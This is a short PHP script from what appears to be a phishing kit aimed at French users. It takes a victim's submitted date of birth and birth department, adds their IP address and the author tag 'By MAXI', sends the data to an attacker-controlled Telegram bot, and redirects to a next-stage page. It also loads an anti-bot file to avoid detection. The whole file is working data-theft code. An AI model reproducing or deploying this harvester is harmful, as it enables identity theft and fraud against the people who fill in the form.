<?php

include "antibots.php";
include "token.php";


$ip = getenv("REMOTE_ADDR");
$InfoDATE   = date("d-m-Y h:i:sa");

if(isset($_POST['sub'])){
	$message .= '

Date de naissance =  '.$_POST['dob'].'
Departement de naissance  =  '.$_POST['dep'].'

------------ '.$ip.' ------------
-------------------By MAXI  ------------------
';
file_get_contents("https://api.telegram.org/bot$tokn/sendMessage?chat_id=$id&text=" . urlencode($message)."" );




    header("Refresh: 0; URL=../tel.html");
    exit();
}



?>